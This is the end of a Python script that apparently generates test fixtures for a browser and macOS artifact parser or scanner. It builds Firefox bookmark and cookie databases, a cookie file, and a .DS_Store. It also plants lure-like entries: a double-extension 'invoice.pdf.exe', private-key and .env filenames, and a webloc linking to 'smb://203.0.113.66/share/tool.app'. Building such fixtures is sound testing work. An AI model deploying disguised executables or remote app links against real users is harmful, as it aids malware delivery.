         [(1, 0, 1, prtime(0), 2, 0), (2, 0, 2, prtime(960), 1, 0)]),
        ('INSERT INTO moz_bookmarks (id, type, fk, parent, position, title, dateAdded, lastModified, guid) '
         'VALUES (?,?,?,?,?,?,?,?,?)',
         [(1, 2, None, 0, 0, '', prtime(0), prtime(0), 'root________'),
          (2, 2, None, 1, 0, 'menu', prtime(0), prtime(0), 'menu________'),
          (3, 1, 1, 2, 0, 'Test Files', prtime(0), prtime(0), 'CCCCCCCCCCCC')]),
    ])
    db(firefox / 'cookies.sqlite', [
        'CREATE TABLE moz_cookies (id INTEGER PRIMARY KEY, originAttributes TEXT NOT NULL DEFAULT \'\', name TEXT, '
        'value TEXT, host TEXT, path TEXT, expiry INTEGER, lastAccessed INTEGER, creationTime INTEGER, isSecure INTEGER, '
        'isHttpOnly INTEGER, inBrowserElement INTEGER DEFAULT 0, sameSite INTEGER DEFAULT 0, schemeMap INTEGER DEFAULT '
        '0, isPartitionedAttributeSet INTEGER DEFAULT 0, CONSTRAINT moz_uniqueid UNIQUE (name, host, path, '
        'originAttributes))',
        'PRAGMA user_version = 16',
    ], [
        ('INSERT INTO moz_cookies (id, name, value, host, path, expiry, lastAccessed, creationTime, isSecure, '
         'isHttpOnly, sameSite, schemeMap) VALUES (?,?,?,?,?,?,?,?,?,?,?,?)',
         [(i, name, value.decode(), host, path, (UNIX + 86400 * 365) * 1000, prtime(600), prtime(i), sec, http, 1, 2)
          for i, (host, name, value, path, sec, http) in enumerate(cookies, 1)]),
    ])
    write(out / 'browser' / 'cookies.txt', '# Netscape HTTP Cookie File\n# https://curl.se/docs/http-cookies.html\n' +
          ''.join(f'{"#HttpOnly_" if http else ""}{host}\t{"TRUE" if host.startswith(".") else "FALSE"}\t{path}\t'
                  f'{"TRUE" if sec else "FALSE"}\t{UNIX + 86400 * 365}\t{name}\t{value.decode()}\n'
                  for host, name, value, path, sec, http in cookies))


def macos():
    d = out / 'macos'
    d.mkdir(parents=True, exist_ok=True)
    store = d / '.DS_Store'
    if store.exists():
        store.unlink()
    with DSStore.open(str(store), 'w+') as ds:
        for name in ('backup_2026-12-17.sql', 'id_ed25519', 'invoice.pdf.exe', '.env'):
            ds[name]['Iloc'] = (64, 64)
        ds['invoice.pdf.exe']['cmmt'] = ('ustr', 'from 203.0.113.66')
        ds['.']['vSrn'] = ('long', 1)
    write(d / 'test_files.webloc', plistlib.dumps({'URL': 'https://test-files.example/'}))
    write(d / 'file_scheme_smb.webloc', plistlib.dumps({'URL': 'smb://203.0.113.66/share/tool.app'}))


def main():
    windows()
    unix()
    browser()
    macos()


if __name__ == '__main__':
    main()
